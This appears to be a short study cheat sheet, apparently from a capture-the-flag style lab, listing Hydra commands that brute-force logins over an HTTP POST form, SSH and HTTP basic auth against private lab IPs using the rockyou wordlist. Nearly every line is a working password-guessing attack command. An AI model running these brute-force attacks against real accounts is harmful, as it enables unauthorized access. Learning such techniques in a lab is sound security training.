### http-post-form
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect" -V`

### ssh
`hydra -l molly -P /usr/share/wordlists/rockyou.txt 10.10.211.198 ssh -V `

### popup box
`hydra -l bob -P ..rockyou.txt 10.10.104.245 http-get /protected`

The trick here is to separately set the IP and PATH

### Others
If it's not working, try ZAP and Burp